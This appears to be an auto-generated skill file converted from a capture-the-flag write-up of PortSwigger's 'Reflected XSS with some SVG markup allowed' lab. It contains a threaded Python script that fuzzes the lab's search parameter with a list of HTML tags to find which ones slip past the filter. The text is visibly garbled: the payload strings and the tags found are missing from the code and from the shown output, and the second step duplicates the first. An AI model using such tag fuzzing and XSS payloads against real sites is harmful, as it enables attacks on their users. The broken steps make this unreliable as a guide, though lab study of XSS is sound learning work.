---
id: challenge-reflected-xss-with-some-svg-markup-allowed-b3e32e
name: Reflected XSS with some SVG markup allowed
description: Welcome to my another writeup! In this Portswigger Labs lab, you'll learn: Reflected XSS with some SVG markup allowed! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★☆☆☆☆☆☆☆☆☆
category: web
triggers: [reflected xss with some svg markup allowed, xss, unknown, reflected, some, svg, markup, allowed]
tools: [python]
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: siunam321-ctf-writeups-277d5466f5bc
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Reflected XSS with some SVG markup allowed

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `siunam321-ctf-writeups-277d5466f5bc.json` (`TECH-A92B0AFEF7CB6097`)
**Source validation:** `imported`

## When to use

- Reflected XSS with some SVG markup allowed
- xss
- Unknown

## Steps

### 1. Exploitation

Home page: In here, we can see there is a search box. Let's try to inject some JavaScript codes: However, the application blocks us. To see which tags are allowed, we can fuzz it via a python script: Now, we can go to PortSwigger's Cross-site scripting (XSS) cheat sheet to choose which payload work for us. Let's try and tag: This payload looks good. Let's try it: It worked!

```python
#!/usr/bin/env python3

import requests
from threading import Thread
from time import sleep

def sendRequest(tag):
    payload = f''
    url = f'https://0a89003e042b9254c06b9f6200a2001a.web-security-academy.net/?search={payload}'

    requestResult = requests.get(url)

    if 'Tag is not allowed' not in requestResult.text:
        print(f'[+] Found valid tag: {payload}')

def main():
    # From PortSwigger's Cross-site scripting (XSS) cheat sheet:
    # https://portswigger.net/web-security/cross-site-scripting/cheat-sheet
    listTags = ['a', 'a2', 'abbr', 'acronym', 'address', 'animate', 'animatemotion', 'animatetransform', 'applet', 'area', 'article', 'aside', 'audio', 'audio2', 'b', 'bdi', 'bdo', 'big', 'blink', 'blockquote', 'body', 'br', 'button', 'canvas', 'caption', 'center', 'cite', 'code', 'col', 'colgroup', 'command', 'content', 'custom tags', 'data', 'datalist', 'dd', 'del', 'details', 'dfn', 'dialog', 'dir', 'div', 'dl', 'dt', 'element', 'em', 'embed', 'fieldset', 'figcaption', 'figure', 'font', 'footer', 'form', 'frame', 'frameset', 'h1', 'head', 'header', 'hgroup', 'hr', 'html', 'i', 'iframe', 'iframe2', 'image', 'image2', 'image3', 'img', 'img2', 'input', 'input2', 'input3', 'input4', 'ins', 'kbd', 'keygen', 'label', 'legend', 'li', 'link', 'listing', 'main', 'map', 'mark', 'marquee', 'menu', 'menuitem', 'meta', 'meter', 'multicol', 'nav', 'nextid', 'nobr', 'noembed', 'noframes', 'noscript', 'object', 'ol', 'optgroup', 'option', 'output', 'p', 'param', 'picture', 'plaintext', 'pre', 'progress', 'q', 'rb', 'rp', 'rt', 'rtc', 'ruby', 's', 'samp', 'script', 'section', 'select', 'set', 'shadow', 'slot', 'small', 'source', 'spacer', 'span', 'strike', 'strong', 'style', 'sub', 'summary', 'sup', 'svg', 'table', 'tbody', 'td', 'template', 'textarea', 'tfoot', 'th', 'thead', 'time', 'title', 'tr', 'track', 'tt', 'u', 'ul', 'var', 'video', 'video2', 'wbr', 'xmp']

    for tag in listTags:
        thread = Thread(target=sendRequest, args=(tag,))
        thread.start()
        sleep(0.2)

if __name__ == '__main__':
    main()
```

**Expected:** ┌──(root🌸siunam)-[~/ctf/Portswigger-Labs/Cross-Site-Scripting] └─# python3 tag_fuzzing.py [+] Found valid tag: [+] Found valid tag: [+] Found valid tag: [+] Found valid tag:

### 2. Exploitation (command 2)

Home page: In here, we can see there is a search box. Let's try to inject some JavaScript codes: However, the application blocks us. To see which tags are allowed, we can fuzz it via a python script: Now, we can go to PortSwigger's Cross-site scripting (XSS) cheat sheet to choose which payload work for us. Let's try and tag: This payload looks good. Let's try it: It worked! Documented artifact:

**Expected:** ┌──(root🌸siunam)-[~/ctf/Portswigger-Labs/Cross-Site-Scripting] └─# python3 tag_fuzzing.py [+] Found valid tag: [+] Found valid tag: [+] Found valid tag: [+] Found valid tag:

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
